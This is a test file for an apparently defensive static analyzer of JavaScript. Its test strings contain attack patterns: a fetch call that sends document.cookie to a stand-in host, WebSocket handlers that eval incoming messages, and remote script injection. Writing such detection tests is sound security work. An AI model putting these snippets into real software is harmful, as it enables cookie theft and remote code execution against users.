import test from 'node:test';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { analyze } from '../src/index.js';

const ids = (report) => report.findings.map((finding) => finding.id);

test('detects dynamic execution sinks and does not execute submitted code', () => {
  const report = analyze('globalThis.__fixtureRan = true; eval(input); new Function(input); setTimeout(input, 1);');
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.equal(globalThis.__fixtureRan, undefined);
  assert.doesNotThrow(() => JSON.stringify(report));
});

test('extracts a WebSocket endpoint from constructor syntax', () => {
  const report = analyze("const ws = new WebSocket('wss://control.example.net/socket');");
  assert.ok(ids(report).includes('websocket'));
  assert.ok(report.indicators.websocketUrls.includes('wss://control.example.net/socket'));
});

test('detects network requests and sensitive browser data access', () => {
  const report = analyze("fetch('https://example.net/upload', {body: document.cookie}); localStorage.getItem('key');");
  assert.ok(ids(report).includes('network-request'));
  assert.ok(ids(report).includes('sensitive-browser-data'));
});

test('detects dynamic script source assignment without treating standalone Blob creation as injection', () => {
  const report = analyze("const s = document.createElement('script'); s.src = remote; document.body.appendChild(s); URL.createObjectURL(new Blob([payload], {type: 'text/javascript'}));");
  assert.ok(ids(report).includes('script-injection'));
  assert.ok(!ids(report).includes('blob-code'));
});

test('reports static decoding and obfuscation signals', () => {
  const report = analyze("const x = atob('SGVsbG8gZnJvbSBzdGF0aWMgZGF0YQ==');");
  assert.ok(ids(report).includes('obfuscation'));
  assert.ok(report.decodedStrings.some((value) => value.decoded === 'Hello from static data'));
});

test('reports malformed source without throwing or leaking a stack', () => {
  const report = analyze('const x = ;');
  assert.ok(report.metadata.diagnostics.some((value) => value.includes('parse')));
  assert.doesNotThrow(() => JSON.stringify(report));
  assert.ok(!JSON.stringify(report).includes('stack'));
});

test('supplied backdoor fixture is critical with a direct message callback sink', async () => {
  const fixture = await readFile(new URL('./fixtures/websocket-backdoor.js', import.meta.url), 'utf8');
  const source = fixture.slice(3, fixture.lastIndexOf('*/'));
  const report = analyze(source);
  assert.equal(report.risk, 'critical');
  assert.ok(ids(report).includes('remote-code-execution-chain'));
  assert.ok(report.score <= 100);
  assert.equal(globalThis.__fixtureRan, undefined);
});

test('unrelated WebSocket and eval are not joined into a critical chain', () => {
  const report = analyze("const ws = new WebSocket('wss://example.net'); ws.addEventListener('message', e => console.log(e.data)); eval(other);");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.notEqual(report.risk, 'critical');
});

test('nested functions and unrelated listeners do not prove direct callback execution', () => {
  const nested = analyze("const ws = new WebSocket('wss://example.net'); ws.addEventListener('message', e => { function later() { eval(e.data); } });");
  const unrelated = analyze("new WebSocket('wss://example.net'); other.addEventListener('message', e => eval(e.data));");
  assert.ok(!ids(nested).includes('remote-code-execution-chain'));
  assert.ok(!ids(unrelated).includes('remote-code-execution-chain'));
});

test('same variable name in another function does not prove a WebSocket callback', () => {
  const report = analyze("function setup() { const ws = new WebSocket('wss://example.net'); } function unrelated(ws) { ws.addEventListener('message', e => eval(e.data)); }");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.notEqual(report.risk, 'critical');
});

test('reassigned socket variable does not prove a WebSocket callback', () => {
  const report = analyze("let ws = new WebSocket('wss://example.net'); ws = unrelated; ws.addEventListener('message', e => eval(e.data));");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
});

test('empty and function timer calls do not become dynamic execution or a critical chain', () => {
  const report = analyze("const ws = new WebSocket('wss://example.net'); ws.addEventListener('message', () => { setTimeout(); setInterval(); setTimeout(() => {}, 1); });");
  assert.ok(!ids(report).includes('dynamic-code-execution'));
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.notEqual(report.risk, 'critical');
});

test('socket reassignment in a nested block removes critical-chain proof', () => {
  const report = analyze("let ws = new WebSocket('wss://example.net'); { ws = other; } ws.addEventListener('message', e => eval(e.data));");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
});

test('assignment in an uncalled nested function does not erase outer WebSocket proof', () => {
  const report = analyze("let ws = new WebSocket('wss://example.net'); function unused() { ws = other; } ws.onmessage = e => eval(e.data);");
  assert.ok(ids(report).includes('remote-code-execution-chain'));
  assert.equal(report.risk, 'critical');
});

test('valid classic-script with syntax is analyzed', () => {
  const report = analyze('with (obj) { eval(code); }');
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.match(report.metadata.diagnostics.join(), /could not be resolved statically/);
});

test('score gives a per-rule explanation and remains capped', () => {
  const report = analyze("const ws = new WebSocket('wss://example.net'); ws.onmessage = e => eval(e.data); fetch('https://example.net', {body: document.cookie}); document.createElement('script'); new Blob(['x']); atob('SGVsbG8gZnJvbSBzdGF0aWMgZGF0YQ==');");
  assert.equal(report.score, 100);
  assert.ok(report.scoreBreakdown.some((item) => item.id === 'remote-code-execution-chain' && item.points === 70));
});

test('reports dynamically executed code that cannot be recovered', () => {
  const report = analyze("(function (key) { var code = text.charCodeAt(0) ^ key.charCodeAt(0); try { new Function(code)(); } catch {} })(window.location.hostname);");
  assert.ok(report.findings.some((finding) => finding.id === 'dynamic-code-execution'));
  assert.ok(report.findings.some((finding) => finding.id === 'opaque-code'));
  assert.equal(report.verdict.confidence, 'low');
  assert.ok(report.verdict.reasons.some((reason) => reason.includes('dynamic execution sink')));
  assert.ok(!analyze('new Function("return 1")()').findings.some((finding) => finding.id === 'opaque-code'));
});
